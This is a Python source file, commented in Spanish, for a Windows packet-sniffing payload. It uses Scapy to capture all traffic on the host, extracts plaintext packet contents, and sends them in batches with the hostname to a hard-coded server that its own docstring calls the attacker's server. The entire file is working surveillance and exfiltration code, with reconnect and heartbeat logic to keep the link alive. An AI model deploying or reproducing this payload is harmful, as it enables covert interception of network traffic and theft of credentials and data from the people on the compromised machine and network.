#!/usr/bin/env python3
# sniffer_payload_windows.py - Sniffer para Windows usando Scapy

import socket
import threading
import time
import json
import os
import sys
from datetime import datetime

# Intentar importar scapy
try:
    from scapy.all import sniff, IP, TCP, UDP, ICMP, Raw, ARP, Ether
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False
    print("[!] Scapy no instalado. Ejecuta: pip install scapy")

# ========== CONFIGURACIÓN ==========
SERVER_HOST = "192.168.50.27"
SERVER_PORT = 5555
# ===================================

class SnifferWindows:
    def __init__(self):
        self.running = True
        self.paquetes = []
        self.sock = None
        self.lock = threading.Lock()
        self.is_sniffing = False

    def conectar(self):
        """Conecta al servidor del atacante"""
        while self.running:
            try:
                self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.sock.settimeout(5)
                self.sock.connect((SERVER_HOST, SERVER_PORT))
                print("[*] Conectado al servidor")
                return True
            except Exception as e:
                print(f"[!] Error conexión: {e}, reintento en 5s...")
                time.sleep(5)
        return False

    def analizar_paquete(self, packet):
        """Analiza el paquete con Scapy y devuelve información"""
        try:
            info = {
                'timestamp': datetime.now().isoformat(),
                'src': '',
                'dst': '',
                'proto': '',
                'payload': '',
                'data': ''
            }
            
            # Obtener capa IP
            if IP in packet:
                info['src'] = packet[IP].src
                info['dst'] = packet[IP].dst
                
                # TCP
                if TCP in packet:
                    info['proto'] = 'TCP'
                    info['data'] = f"TCP {packet[IP].src}:{packet[TCP].sport} -> {packet[IP].dst}:{packet[TCP].dport}"
                    
                    # Buscar payload en texto plano
                    if packet.haslayer(Raw):
                        try:
                            payload = packet[Raw].load.decode('utf-8', errors='ignore')
                            if payload and payload.strip():
                                info['payload'] = payload[:200]  # Limitar longitud
                                info['data'] += f" | DATA: {payload[:100]}"
                        except:
                            pass
                
                # UDP
                elif UDP in packet:
                    info['proto'] = 'UDP'
                    info['data'] = f"UDP {packet[IP].src}:{packet[UDP].sport} -> {packet[IP].dst}:{packet[UDP].dport}"
                    
                    if packet.haslayer(Raw):
                        try:
                            payload = packet[Raw].load.decode('utf-8', errors='ignore')
                            if payload and payload.strip():
                                info['payload'] = payload[:200]
                                info['data'] += f" | DATA: {payload[:100]}"
                        except:
                            pass
                
                # ICMP
                elif ICMP in packet:
                    info['proto'] = 'ICMP'
                    info['data'] = f"ICMP {packet[IP].src} -> {packet[IP].dst}"
                
                else:
                    info['proto'] = 'IP'
                    info['data'] = f"IP {packet[IP].src} -> {packet[IP].dst}"
            
            # ARP
            elif ARP in packet:
                info['proto'] = 'ARP'
                info['src'] = packet[ARP].psrc if packet[ARP].psrc else 'Unknown'
                info['dst'] = packet[ARP].pdst if packet[ARP].pdst else 'Unknown'
                info['data'] = f"ARP: {info['src']} -> {info['dst']}"
            
            else:
                info['proto'] = 'Other'
                info['data'] = f"Otro protocolo: {packet.summary()[:100]}"
            
            return info
            
        except Exception as e:
            return {
                'timestamp': datetime.now().isoformat(),
                'src': 'Error',
                'dst': 'Error',
                'proto': 'Error',
                'payload': '',
                'data': f"Error analizando: {str(e)[:50]}"
            }

    def packet_callback(self, packet):
        """Callback para Scapy"""
        if not self.running:
            return
        
        info = self.analizar_paquete(packet)
        
        with self.lock:
            self.paquetes.append(info)
            print(f"[+] {info['data']}")
            
            if len(self.paquetes) >= 3:
                self.enviar()

    def capturar(self):
        """Inicia la captura con Scapy"""
        if not SCAPY_AVAILABLE:
            print("[✗] Scapy no está instalado")
            print("[!] Instala con: pip install scapy")
            return False
        
        print("[✓] Scapy cargado correctamente")
        print("[*] Iniciando captura de paquetes...")
        
        self.is_sniffing = True
        self.running = True
        
        try:
            # Linux necesita sudo, Windows con Npcap funciona
            sniff(prn=self.packet_callback, store=0, stop_filter=lambda x: not self.running)
        except Exception as e:
            print(f"[!] Error capturando: {e}")
            print("[!] En Windows, ejecuta como Administrador y asegúrate de tener Npcap")
            return False
        
        return True

    def enviar(self):
        """Envía los paquetes capturados al servidor"""
        if not self.paquetes:
            return
        
        with self.lock:
            datos = {
                'tipo': 'sniffer',
                'hostname': socket.gethostname(),
                'sistema': 'windows',
                'timestamp': datetime.now().isoformat(),
                'paquetes': self.paquetes.copy()
            }
            self.paquetes = []
        
        try:
            self.sock.send(json.dumps(datos, default=str).encode('utf-8'))
            print(f"[→] Enviados {len(datos['paquetes'])} paquetes")
        except Exception as e:
            print(f"[!] Error enviando: {e}")
            self.sock = None

    def heartbeat(self):
        """Mantiene la conexión activa"""
        while self.running:
            time.sleep(20)
            if self.sock:
                try:
                    self.sock.send(b'ping')
                    self.sock.recv(1024)
                except:
                    self.sock = None
                    self.conectar()

    def start(self):
        """Inicia el sniffer"""
        print("=" * 50)
        print("   SNIFFER WINDOWS (SCAPY)")
        print("=" * 50)
        print(f"[*] Servidor: {SERVER_HOST}:{SERVER_PORT}")
        print("[*] Analizando tráfico de red...")
        print("-" * 50)
        
        if not SCAPY_AVAILABLE:
            print("[!] Instala Scapy: pip install scapy")
            return
        
        if not self.conectar():
            return
        
        threading.Thread(target=self.heartbeat, daemon=True).start()
        
        # Ejecutar captura en hilo separado
        sniff_thread = threading.Thread(target=self.capturar, daemon=True)
        sniff_thread.start()
        
        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] Deteniendo sniffer...")
            self.running = False

if __name__ == "__main__":
    sniffer = SnifferWindows()
    sniffer.start()